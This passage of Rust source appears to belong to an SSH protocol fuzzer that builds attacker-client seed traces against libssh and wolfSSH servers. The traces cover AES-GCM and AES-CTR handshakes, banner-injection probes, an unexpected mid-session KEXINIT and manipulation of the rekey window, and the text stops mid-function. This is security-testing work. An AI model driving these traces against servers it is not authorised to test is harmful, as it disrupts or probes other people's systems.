// `fn_encrypt_packet_aesgcm(msg, key, iv, fn_u32_auto)`, with `key` and `iv` one-node
// variables. The key-derivation and exchange-hash trees (842 nodes in one step of
// `seed_client_attacker_rekey_complete`) leave the recipes, so every step stays far
// under the caps, and a DY mutation lands on the message rather than on key material.
// Key, IV and session id stay replaceable as one-node variables.
//
// Every sealed step carries all the precomputations it reads, so skipping, swapping
// or repeating steps of one key epoch behaves as with inline keys. At the edge of an
// epoch it can differ, and the execution stops at the step:
//   * Into a cleartext step: a sealed recipe, or one of its key, IV or session-id variables, that a
//     Swap or ReplaceReuse mutation moves into a step before the first sealed one (e.g. the
//     cleartext NEWKEYS) cannot read epoch 0's labels, which no step has stored yet (`Unable to
//     find variable ... c2s_key_0@...`). Inline keys would still send the packet there once the
//     peer's key exchange reply is known.
//   * Across a rekey: a step of the new epoch evaluates that epoch's keys before its recipe, so
//     without the peer's rekey replies it stops there, and a recipe moved into a step of the
//     previous epoch cannot read the new epoch's labels. Inline keys would still send a packet in
//     both cases.
//
// A label query resolves to the first value stored under that label. All steps of
// one key epoch compute that value from the same peer messages, so the first is the
// right one. A DY mutation replacing a term everywhere in the trace (puffin's `Global`
// scope) also rewrites these precomputations, so an edited KEXINIT stays in the
// exchange hash computed over it.

/// The AES-GCM key material of one key epoch of the attacker's connection with `peer`,
/// as the precomputations of every step sealed under it (see [`sealed_step`]): the
/// epoch's shared secret K and exchange hash H, the session id, and the keys and IVs
/// of both directions derived from them (RFC 4253 §7.2), which read K, H and the
/// session id by label.
struct SealKeys {
    peer: AgentName,
    epoch: u8,
    /// Whether the attacker plays the client, and so seals c2s and opens s2c.
    seals_c2s: bool,
    precomputations: Vec<Precomputation<SshProtocolTypes>>,
}

impl SealKeys {
    /// Epoch 0 of a client attacker: the first key exchange's K and H. That H is
    /// also the session id.
    fn client(
        peer: AgentName,
        shared: &Term<SshProtocolTypes>,
        exch_hash: &Term<SshProtocolTypes>,
    ) -> Self {
        Self::new(peer, true, 0, Vec::new(), shared, exch_hash)
    }

    /// Epoch 0 of a server attacker, which seals s2c and opens c2s.
    fn server(
        peer: AgentName,
        shared: &Term<SshProtocolTypes>,
        exch_hash: &Term<SshProtocolTypes>,
    ) -> Self {
        Self::new(peer, false, 0, Vec::new(), shared, exch_hash)
    }

    /// The next key epoch, after a rekey: that key exchange's K and H. The session id
    /// stays the first H (RFC 4253 §7.2). Its steps precompute this epoch's material
    /// first, so `shared` and `exch_hash` can read it, e.g. to decrypt the peer's
    /// rekey messages with [`Self::open_key`] and [`Self::open_iv`].
    fn rekey(&self, shared: &Term<SshProtocolTypes>, exch_hash: &Term<SshProtocolTypes>) -> Self {
        let inherited = self.precomputations.clone();
        Self::new(
            self.peer,
            self.seals_c2s,
            self.epoch + 1,
            inherited,
            shared,
            exch_hash,
        )
    }

    fn new(
        peer: AgentName,
        seals_c2s: bool,
        epoch: u8,
        inherited: Vec<Precomputation<SshProtocolTypes>>,
        shared: &Term<SshProtocolTypes>,
        exch_hash: &Term<SshProtocolTypes>,
    ) -> Self {
        let mut keys = Self {
            peer,
            epoch,
            seals_c2s,
            precomputations: inherited,
        };
        let k = keys.var::<SharedSecret>("shared_secret");
        let h = keys.var::<ExchangeHash>("exchange_hash");
        let sid = keys.sid();
        let mut own = vec![
            (keys.label("shared_secret"), shared.clone()),
            // H hashes K: reading it by label evaluates the key exchange once per step.
            (
                keys.label("exchange_hash"),
                with_subterm_replaced(exch_hash, shared, &k),
            ),
        ];
        if epoch == 0 {
            own.push((keys.sid_label(), term! { fn_session_id_from_hash((@h)) }));
        }
        own.extend([
            (
                keys.label("c2s_key"),
                term! { fn_derive_aes_key_c2s((@k), (@h), (@sid)) },
            ),
            (
                keys.label("c2s_iv"),
                term! { fn_derive_iv_c2s((@k), (@h), (@sid)) },
            ),
            (
                keys.label("s2c_key"),
                term! { fn_derive_aes_key_s2c((@k), (@h), (@sid)) },
            ),
            (
                keys.label("s2c_iv"),
                term! { fn_derive_iv_s2c((@k), (@h), (@sid)) },
            ),
        ]);
        keys.precomputations
            .extend(own.into_iter().map(|(label, recipe)| Precomputation {
                label: Some(label),
                recipe,
            }));
        keys
    }

    /// The label of `name` in this key epoch, e.g. `c2s_key_0@1` for agent 1.
    fn label(&self, name: &str) -> String {
        format!("{name}_{}@{}", self.epoch, self.peer)
    }

    fn sid_label(&self) -> String {
        format!("session_id@{}", self.peer)
    }

    fn var<T: 'static>(&self, name: &str) -> Term<SshProtocolTypes> {
        label_ref::<T>(&self.label(name))
    }

    /// The session id, e.g. for a message that signs it (`fn_sign_userauth_attacker_authorized`).
    fn sid(&self) -> Term<SshProtocolTypes> {
        label_ref::<SessionId>(&self.sid_label())
    }

    /// The key the attacker seals with: c2s for a client attacker, s2c for a server one.
    fn seal_key(&self) -> Term<SshProtocolTypes> {
        self.var::<SshBytes>(if self.seals_c2s { "c2s_key" } else { "s2c_key" })
    }

    fn seal_iv(&self) -> Term<SshProtocolTypes> {
        self.var::<SshBytes>(if self.seals_c2s { "c2s_iv" } else { "s2c_iv" })
    }

    /// The key of the peer's packets, to read what it sent (`fn_decrypted_message`).
    fn open_key(&self) -> Term<SshProtocolTypes> {
        self.var::<SshBytes>(if self.seals_c2s { "s2c_key" } else { "c2s_key" })
    }

    fn open_iv(&self) -> Term<SshProtocolTypes> {
        self.var::<SshBytes>(if self.seals_c2s { "s2c_iv" } else { "c2s_iv" })
    }
}

/// `term` with every sub-term equal to `from` replaced by `to`.
fn with_subterm_replaced(
    term: &Term<SshProtocolTypes>,
    from: &Term<SshProtocolTypes>,
    to: &Term<SshProtocolTypes>,
) -> Term<SshProtocolTypes> {
    if term == from {
        return to.clone();
    }
    match &term.term {
        DYTerm::Application(f, args) => Term::from(DYTerm::Application(
            f.clone(),
            args.iter()
                .map(|arg| with_subterm_replaced(arg, from, to))
                .collect(),
        )),
        DYTerm::Variable(_) => term.clone(),
    }
}

/// A one-node variable that reads the value precomputed under `label`.
fn label_ref<T: 'static>(label: &str) -> Term<SshProtocolTypes> {
    Term::from(DYTerm::Variable(Signature::new_var_with_type::<
        T,
        SshQueryMatcher,
    >(
        Some(Source::Label(Some(label.to_string()))),
        None,
        0,
    )))
}

/// The input step that sends `msg` to `keys.peer`, AES-GCM-sealed under `keys`. Its
/// recipe is `fn_encrypt_packet_aesgcm(msg, key, iv, fn_u32_auto)`; the key material
/// is the step's precomputations. The counter is the `fn_u32_auto` sentinel, which
/// `preprocess_trace` numbers by wire position within the key epoch.
fn sealed_step(keys: &SealKeys, msg: &Term<SshProtocolTypes>) -> Step<SshProtocolTypes> {
    let (key, iv) = (keys.seal_key(), keys.seal_iv());
    Step {
        agent: keys.peer,
        action: Action::Input(InputAction {
            precomputations: keys.precomputations.clone(),
            recipe: term! { fn_encrypt_packet_aesgcm((@msg), (@key), (@iv), (fn_u32_auto)) },
        }),
    }
}

/// [`sealed_step`] for a message of a rekey that reads the rekey's own key material: sealed under
/// `keys`, the epoch it goes out in, with the precomputations of `next`, the rekey's epoch, which
/// hold those of `keys` too. E.g. a server's KEX_ECDH_REPLY of a rekey, sent under the first keys,
/// signs the rekey's exchange hash.
fn sealed_step_reading(
    keys: &SealKeys,
    next: &SealKeys,
    msg: &Term<SshProtocolTypes>,
) -> Step<SshProtocolTypes> {
    let mut step = sealed_step(keys, msg);
    if let Action::Input(input) = &mut step.action {
        input.precomputations = next.precomputations.clone();
    }
    step
}

// ── KEXINIT terms of the AES-GCM seeds (F-41) ─────────────────────────────────

/// A KEXINIT offering curve25519-sha256, aes256-gcm@openssh.com, hmac-sha2-256 and no
/// compression, which libssh and wolfSSH both negotiate, with `host_keys` as its host-key
/// algorithms. It is built from its fields so that a DY mutation can change any of them.
fn kexinit_aesgcm_term(
    cookie: &Term<SshProtocolTypes>,
    host_keys: &Term<SshProtocolTypes>,
) -> Term<SshProtocolTypes> {
    term! {
        fn_kex_init(
            (@cookie),
            (fn_kex_algos((fn_namelist_1((fn_algo_curve25519_sha256))))),
            (@host_keys),
            (fn_enc_algos((fn_namelist_1((fn_algo_aes256_gcm))))),
            (fn_enc_algos((fn_namelist_1((fn_algo_aes256_gcm))))),
            (fn_mac_algos((fn_namelist_1((fn_algo_hmac_sha2_256))))),
            (fn_mac_algos((fn_namelist_1((fn_algo_hmac_sha2_256))))),
            (fn_comp_algos((fn_namelist_1((fn_algo_none))))),
            (fn_comp_algos((fn_namelist_1((fn_algo_none))))),
            (fn_namelist_empty),
            (fn_namelist_empty),
            (fn_false)
        )
    }
}

/// The client KEXINIT of the AES-GCM seeds; same wire bytes as `fn_client_kexinit_aesgcm`.
fn client_kexinit_aesgcm(cookie: &Term<SshProtocolTypes>) -> Term<SshProtocolTypes> {
    let host_keys = term! {
        fn_sig_schemes((fn_namelist_append((fn_namelist_1((fn_algo_rsa_sha2_512))), (fn_algo_rsa_sha2_256))))
    };
    kexinit_aesgcm_term(cookie, &host_keys)
}

/// The server KEXINIT of the AES-GCM seeds; same wire bytes as `fn_server_kexinit_aesgcm`. It
/// offers only rsa-sha2-256, the algorithm of the signature the server-attacker seeds produce.
fn server_kexinit_aesgcm(cookie: &Term<SshProtocolTypes>) -> Term<SshProtocolTypes> {
    let host_keys = term! { fn_sig_schemes((fn_namelist_1((fn_algo_rsa_sha2_256)))) };
    kexinit_aesgcm_term(cookie, &host_keys)
}

// ── Seed: client attacker full handshake over AES-256-GCM ─────────────────────
//
// Same shape as seed_client_attacker_full but forces aes256-gcm@openssh.com
// (offered by BOTH libssh and wolfSSH), so this single seed completes the full
// handshake + encrypted record layer against both implementations. The fuzzer
// is the client; the libssh/wolfSSH server is the PUT.
pub fn seed_client_attacker_full_aesgcm(server: AgentName) -> Trace<SshProtocolTypes> {
    let server_banner_id =
        term! { fn_banner_id(((server, 0)[Some(SshQueryMatcher::Banner)]/RawSshMessage)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };

    // Client KEXINIT built from its fields, offering only aes256-gcm.
    let our_kexinit = client_kexinit_aesgcm(&term! { fn_placeholder_16bytes });

    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    // AES-256-GCM key material: the steps seal c2s, the channel number is read s2c.
    let keys = SealKeys::client(server, &shared, &exch_hash);
    let key_s2c = keys.open_key();
    let iv_s2c = keys.open_iv();

    // AES-GCM invocation counter = per-direction packet index since NewKeys (0,1,2,3).
    let svc_req = term! { fn_service_request((fn_ssh_userauth)) };
    let auth_req = term! {
        fn_user_auth_request((fn_username_attacker_authorized), (fn_ssh_connection), (fn_method_password),
                             (fn_password_auth_data((fn_password_attacker_authorized))))
    };
    let chan_open = term! {
        fn_channel_open((fn_channel_session), (fn_channel_id_0), (fn_window_size_default), (fn_max_packet_size_default),
                        (fn_empty_bytes_vec))
    };
    // The channel the server confirmed (its sender_channel), read from its decrypted
    // CHANNEL_OPEN_CONFIRMATION: the CHANNEL_REQUEST addresses it (RFC 4254 §5.1).
    let chan = term! { fn_s2c_confirmation_sender_channel(((server, *)/RawSshMessageFlight), (@key_s2c), (@iv_s2c)) };
    let chan_req = term! {
        fn_channel_request((@chan), (fn_channel_exec), (fn_true),
                           (fn_exec_payload((fn_exec_command_userauth))))
    };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(server), // KEXINIT
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            sealed_step(&keys, &svc_req),
            OutputAction::new_step(server), // SERVICE_ACCEPT
            sealed_step(&keys, &auth_req),
            OutputAction::new_step(server), // USERAUTH_SUCCESS / FAILURE
            sealed_step(&keys, &chan_open),
            OutputAction::new_step(server), // CHANNEL_OPEN_CONFIRMATION
            sealed_step(&keys, &chan_req),
            OutputAction::new_step(server), // CHANNEL_SUCCESS
        ],
        ..Default::default()
    }
}

/// Banner/version probe builder, written after the campaigns surfaced the banner
/// divergence class (libssh "too large banner" vs wolfSSH carrying on), to test two
/// hypotheses: H2, does each stack accept an over-long identification line; H3, do they
/// treat a control byte inside it the same way. A completing
/// AES-256-GCM client-attacker handshake (mirrors `seed_client_attacker_full_aesgcm`,
/// truncated at USERAUTH_REQUEST) whose WIRE banner and H-input V_C are both
/// replaced by a caller-supplied out-of-spec pair. Because puffin reconstructs H
/// from `vc`, a PUT completes to USERAUTH_{SUCCESS,FAILURE} IFF it binds exactly
/// that RFC 4253 §8-canonical V_C; if instead it rejects the banner (or normalizes
/// it to something else) the c2s AEAD keys diverge and it never reaches auth. A
/// cross-PUT accept/reject asymmetry is therefore a real RFC 4253 §4.2 banner
/// conformance divergence (H2); a split on the whitespace/control variants is a
/// normalization divergence (H3 — transcript-injection viable). Not registered in
/// any corpus (diverges by design; callable reproducer only).
#[allow(dead_code)]
fn banner_probe_seed(
    server: AgentName,
    banner_wire: Term<SshProtocolTypes>,
    vc: Term<SshProtocolTypes>,
) -> Trace<SshProtocolTypes> {
    let server_banner_id =
        term! { fn_banner_id(((server, 0)[Some(SshQueryMatcher::Banner)]/RawSshMessage)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };

    let our_kexinit = client_kexinit_aesgcm(&term! { fn_placeholder_16bytes });

    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    // H reconstructed from the caller's canonical V_C (not fn_puffin_id).
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (@vc), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    let keys = SealKeys::client(server, &shared, &exch_hash);

    let svc_req = term! { fn_service_request((fn_ssh_userauth)) };
    let auth_req = term! {
        fn_user_auth_request((fn_username_attacker_authorized), (fn_ssh_connection), (fn_method_password),
                             (fn_password_auth_data((fn_password_attacker_authorized))))
    };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner((@banner_wire)) }),
            OutputAction::new_step(server), // KEXINIT
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            sealed_step(&keys, &svc_req),
            OutputAction::new_step(server), // SERVICE_ACCEPT
            sealed_step(&keys, &auth_req),
            OutputAction::new_step(server), // USERAUTH_SUCCESS / FAILURE
        ],
        ..Default::default()
    }
}

/// CONTROLLED conformance test for the injected-KexInit divergence. Identical to
/// seed_client_attacker_full_aesgcm, but injects ONE valid, uncorrupted KEXINIT
/// (encrypted, counter 0) as the first post-NewKeys packet — a client-initiated
/// rekey trigger (RFC 4253 §9) — then proceeds straight to the auth flow WITHOUT
/// completing the rekey (no KEXDH_INIT / NEWKEYS). Everything else is the clean
/// 0-diff handshake, so any divergence isolates how each stack handles an
/// unexpected mid-session KEXINIT: a strict stack must respond with its own
/// KEXINIT and reject the non-KEX follow-up (or abort); a lenient stack ignores
/// the KEXINIT and authenticates anyway. Counters shift by 1 (inject=0, svc=1,
/// auth=2, chan=3,4).
pub fn seed_client_attacker_kexinit_injection(server: AgentName) -> Trace<SshProtocolTypes> {
    let server_banner_id =
        term! { fn_banner_id(((server, 0)[Some(SshQueryMatcher::Banner)]/RawSshMessage)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };
    let our_kexinit = client_kexinit_aesgcm(&term! { fn_placeholder_16bytes });
    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    let keys = SealKeys::client(server, &shared, &exch_hash);

    // Injected valid rekey KEXINIT (encrypted, counter 0).
    let inject_kexinit = client_kexinit_aesgcm(&term! { fn_cookie_zeros });
    let svc_req = term! { fn_service_request((fn_ssh_userauth)) };
    let auth_req = term! {
        fn_user_auth_request((fn_username_attacker_authorized), (fn_ssh_connection), (fn_method_password),
                             (fn_password_auth_data((fn_password_attacker_authorized))))
    };
    let chan_open = term! {
        fn_channel_open((fn_channel_session), (fn_channel_id_0), (fn_window_size_default), (fn_max_packet_size_default),
                        (fn_empty_bytes_vec))
    };
    let chan_req = term! {
        fn_channel_request((fn_channel_id_0), (fn_channel_exec), (fn_true),
                           (fn_exec_payload((fn_exec_command_userauth))))
    };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(server), // KEXINIT
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            sealed_step(&keys, &inject_kexinit),
            OutputAction::new_step(server), // KEXINIT
            sealed_step(&keys, &svc_req),
            OutputAction::new_step(server), // SERVICE_ACCEPT
            sealed_step(&keys, &auth_req),
            OutputAction::new_step(server), // USERAUTH_SUCCESS / FAILURE
            sealed_step(&keys, &chan_open),
            OutputAction::new_step(server), // CHANNEL_OPEN_CONFIRMATION
            sealed_step(&keys, &chan_req),
            OutputAction::new_step(server), // CHANNEL_SUCCESS
        ],
        ..Default::default()
    }
}

/// Honest, 0-diff rekey seed instrumented for RFC 4253 §7.1 auto-discovery. It is
/// `seed_client_attacker_rekey` (pubkey-A auth, then a COMPLETE client-initiated
/// re-KEX — KEXINIT / ECDH_INIT / NEWKEYS — all encrypted under the first keys)
/// with two changes:
///   1. every c2s counter is the `fn_u32_auto` sentinel, resolved per-execution by
///      [`SshProtocolTypes::preprocess_trace`](crate::protocol::SshProtocolTypes) to the packet's
///      true wire position (index since the last NEWKEYS); and
///   2. one honest `CHANNEL_OPEN` application packet is placed BEFORE the re-KEX (the connection is
///      already established, so both stacks answer it identically — the seed stays 0-diff, as
///      required: a divergent seed is consumed as an objective on load and empties the fuzzing
///      corpus).
///
/// Layout (post-NEWKEYS, all epoch-1): svc(0), auth(1), chan_open(2), then the
/// complete re-KEX kexinit(3) / ecdh_init(4) / newkeys(5). Both the channel open
/// and the completed re-KEX are individually proven 0-diff (see
/// `seed_client_attacker_channel_data` and `seed_client_attacker_rekey`).
///
/// This realizes the §7.1 discovery goal via a SINGLE adjacent `SwapMutator`
/// transposition of `chan_open` and the rekey `KEXINIT`: `chan_open` then lands
/// INSIDE the rekey window (after the client's KEXINIT, before it completes), so
/// the server receives non-KEX traffic during a pending re-exchange — exactly the
/// §7.1 state, on which libssh (withholds non-KEX traffic while a rekey is pending)
/// and wolfSSH (proceeds) diverge. The counter-renumbering pass is what makes this
/// reachable: after the swap the two packets exchange wire positions, so their
/// AES-GCM invocation counters must swap too. With fixed `fn_u32_N` counters the
/// moved packets would fail their GCM tag and be silently dropped (rekey never
/// starts → §7.1 never observed); the `fn_u32_auto` sentinel auto-renumbers them to
/// valid consecutive epoch-1 counters, so the server actually PROCESSES the channel
/// open mid-rekey and the transcript oracle surfaces the divergence.
///
/// In the `with-divergent` corpus only (single-PUT); its mutated §7.1 descendants diverge
/// by design.
pub fn seed_client_attacker_rekey_channel_auto(server: AgentName) -> Trace<SshProtocolTypes> {
    let server_banner_id =
        term! { fn_banner_id(((server, 0)[Some(SshQueryMatcher::Banner)]/RawSshMessage)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };
    let our_kexinit = client_kexinit_aesgcm(&term! { fn_placeholder_16bytes });
    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    let keys = SealKeys::client(server, &shared, &exch_hash);
    let sid = keys.sid();

    // Auth first (publickey, userAttackerAuthorized) so the connection is established — libssh's
    // packet filter only permits a rekey KEXINIT once established. Counters auto:
    // svc->0, auth->1.
    let svc_req = term! { fn_service_request((fn_ssh_userauth)) };
    let sig = term! {
        fn_sign_userauth_attacker_authorized((fn_userauth_algo_rsa_sha2_256), (@sid), (fn_username_attacker_authorized), (fn_ssh_connection), (fn_client_attacker_authorized_pubkey_blob))
    };
    let auth_req = term! {
        fn_user_auth_request(
            (fn_username_attacker_authorized), (fn_ssh_connection), (fn_method_publickey),
            (fn_publickey_auth_data((fn_userauth_algo_rsa_sha2_256), (fn_client_attacker_authorized_pubkey_blob), (fn_userauth_algo_rsa_sha2_256), (@sig)))
        )
    };

    // Honest CHANNEL_OPEN on the established connection (auto -> 2). Placed BEFORE
    // the re-KEX so the un-mutated seed is 0-diff; a single adjacent swap with the
    // rekey KEXINIT moves it into the incomplete-rekey window (§7.1).
    let chan_open = term! {
        fn_channel_open((fn_channel_session), (fn_channel_id_0), (fn_window_size_default), (fn_max_packet_size_default),
                        (fn_empty_bytes_vec))
    };

    // Complete client-initiated re-KEX under the first keys (auto -> 3,4,5).
    let rekey_kexinit = term! {
        fn_kex_init(
            (fn_cookie_zeros),
            (fn_kex_algos((fn_namelist_1((fn_algo_curve25519_sha256))))),
            (fn_sig_schemes((fn_namelist_append((fn_namelist_1((fn_algo_rsa_sha2_512))), (fn_algo_rsa_sha2_256))))),
            (fn_enc_algos((fn_namelist_1((fn_algo_aes256_gcm))))),
            (fn_enc_algos((fn_namelist_1((fn_algo_aes256_gcm))))),
            (fn_mac_algos((fn_namelist_1((fn_algo_hmac_sha2_256))))),
            (fn_mac_algos((fn_namelist_1((fn_algo_hmac_sha2_256))))),
            (fn_comp_algos((fn_namelist_1((fn_algo_none))))),
            (fn_comp_algos((fn_namelist_1((fn_algo_none))))),
            (fn_namelist_empty),
            (fn_namelist_empty),
            (fn_false)
        )
    };
    let rekey_ecdh_init = term! { fn_kex_ecdh_init((fn_client_ecdh_pubkey)) };
    let rekey_newkeys = term! { fn_new_keys };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(server), // KEXINIT
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            sealed_step(&keys, &svc_req),
            OutputAction::new_step(server), // SERVICE_ACCEPT
            sealed_step(&keys, &auth_req),
            OutputAction::new_step(server), // USERAUTH_SUCCESS / FAILURE
            sealed_step(&keys, &chan_open),
            OutputAction::new_step(server), // CHANNEL_OPEN_CONFIRMATION
            sealed_step(&keys, &rekey_kexinit),
            OutputAction::new_step(server), // KEXINIT
            sealed_step(&keys, &rekey_ecdh_init),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            sealed_step(&keys, &rekey_newkeys),
        ],
        ..Default::default()
    }
}

/// Client-attacker handshake on the **non-AEAD** suite aes256-ctr +
/// hmac-sha2-256 (both libssh and wolfSSH support it). This drives the separate
/// stream-cipher + separate-HMAC code path — distinct from the AEAD ciphers the
/// other seeds use — and then sends one correctly AES-CTR-encrypted /
/// HMAC-authenticated service-request packet, exercising the server's CTR
/// decrypt + HMAC-verify code. The KEXINIT is synthesized via `fn_kex_init`, so
/// the offered algorithms are mutable sub-terms.
pub fn seed_client_attacker_full_ctr(server: AgentName) -> Trace<SshProtocolTypes> {
    let server_banner_id =
        term! { fn_banner_id(((server, 0)[Some(SshQueryMatcher::Banner)]/RawSshMessage)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };

    let our_kexinit = term! {
        fn_kex_init(
            (fn_placeholder_16bytes),
            (fn_kex_algos((fn_namelist_1((fn_algo_curve25519_sha256))))),
            (fn_sig_schemes((fn_namelist_append((fn_namelist_1((fn_algo_rsa_sha2_512))), (fn_algo_rsa_sha2_256))))),
            (fn_enc_algos((fn_namelist_1((fn_algo_aes256_ctr))))),
            (fn_enc_algos((fn_namelist_1((fn_algo_aes256_ctr))))),
            (fn_mac_algos((fn_namelist_1((fn_algo_hmac_sha2_256))))),
            (fn_mac_algos((fn_namelist_1((fn_algo_hmac_sha2_256))))),
            (fn_comp_algos((fn_namelist_1((fn_algo_none))))),
            (fn_comp_algos((fn_namelist_1((fn_algo_none))))),
            (fn_namelist_empty),
            (fn_namelist_empty),
            (fn_false)
        )
    };
    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    // aes256-ctr enc key ('C'), 16-byte CTR IV ('A'), hmac-sha2-256 key ('E').
    let enc_key = term! { fn_derive_ctr_key_c2s((@shared), (@exch_hash), (fn_session_id_from_hash((@exch_hash)))) };
    let iv = term! { fn_derive_ctr_iv_c2s((@shared), (@exch_hash), (fn_session_id_from_hash((@exch_hash)))) };
    let mac_key = term! { fn_derive_mac_key_c2s((@shared), (@exch_hash), (fn_session_id_from_hash((@exch_hash)))) };

    // AES-CTR keeps a continuous 128-bit counter across packets, so each packet's
    // block_offset is the cumulative number of 16-byte blocks already sent on this
    // direction. ServiceRequest("ssh-userauth") encrypts to 32 bytes = 2 blocks,
    // so the UserAuthRequest that follows starts at block offset 2.
    //   svc_req:  block_offset 0, seqno 3
    //   auth_req: block_offset 2, seqno 4  (libssh emits its claim only after auth)
    let svc_req = term! {
        fn_encrypt_packet_ctr(
            (fn_service_request((fn_ssh_userauth))),
